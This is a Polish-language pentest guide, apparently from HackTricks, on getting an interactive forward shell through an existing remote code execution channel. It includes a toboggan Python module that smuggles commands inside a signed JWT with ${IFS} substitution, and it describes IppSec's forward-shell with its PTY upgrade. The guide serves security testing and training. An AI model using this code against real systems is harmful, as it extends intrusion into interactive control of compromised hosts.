# <span class="translation-source-anchor" id="forward-shells-over-an-existing-rce-channel"></span>Przekazywanie powłoki przez istniejący kanał RCE

{{#include ../banners/hacktricks-training.md}}


Gdy dostępne jest RCE, ale powłoka zwrotna jest blokowana przez zaporę sieciową, NAT lub filtrowanie ruchu wychodzącego, przekazywana powłoka korzystająca z kanału RCE może zapewnić sesję częściowo interaktywną.<sup>[[1]](#references)</sup>

Polecanym do tego narzędziem jest [toboggan](https://github.com/n3rada/toboggan.git), które opakowuje mechanizm wykonywania poleceń w interaktywną sesję.<sup>[[1]](#references)</sup>

Aby użyć toboggan, utwórz moduł Pythona dostosowany do kontekstu RCE docelowego systemu; interfejs modułu wymaga funkcji `execute(command, timeout)`, która zwraca wynik polecenia.<sup>[[1]](#references)</sup> Na przykład moduł o nazwie `nix.py` może mieć następującą strukturę:

```python3
import jwt
import httpx

def execute(command: str, timeout: float = None) -> str:
    # Generate JWT Token embedding the command, using space-to-${IFS} substitution for command execution
    token = jwt.encode(
        {"cmd": command.replace(" ", "${IFS}")}, "!rLsQaHs#*&L7%F24zEUnWZ8AeMu7^", algorithm="HS256"
    )

    response = httpx.get(
        url="https://vulnerable.io:3200",
        headers={"Authorization": f"Bearer {token}"},
        timeout=timeout,
        # ||BURP||
        verify=False,
    )

    # Check if the request was successful
    response.raise_for_status()

    return response.text
```

Uruchom moduł, używając bieżącej składni wiersza poleceń toboggan:<sup>[[1]](#references)</sup>

```shell
toboggan nix.py
```

Rozpocznie to interaktywną sesję. Aby użyć wbudowanego backendu Burp Suite, wpisz `toboggan --request burp_request.xml`; w przypadku backendu opakowującego polecenia użyj `toboggan --exec-wrapper '<command_template>'`.<sup>[[1]](#references)</sup>

Inną możliwością jest implementacja forward-shell autorstwa `IppSec` [**https://github.com/IppSec/forward-shell**](https://github.com/IppSec/forward-shell).<sup>[[2]](#references)</sup>

Należy zmodyfikować następujące elementy:<sup>[[2]](#references)</sup>

- Adres URL podatnego hosta
- Prefiks i sufiks ładunku (jeśli występują)
- Sposób wysłania ładunku (nagłówki? dane? dodatkowe informacje?)

Następnie możesz **wysyłać polecenia** lub użyć polecenia **`upgrade`** , aby uzyskać pełny PTY; implementacja odczytuje wyniki w przybliżeniu co 1,3 sekundy.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [saneczki](https://github.com/n3rada/toboggan)
- [2] [powłoka zwrotna](https://github.com/IppSec/forward-shell)

{{#include ../banners/hacktricks-training.md}}
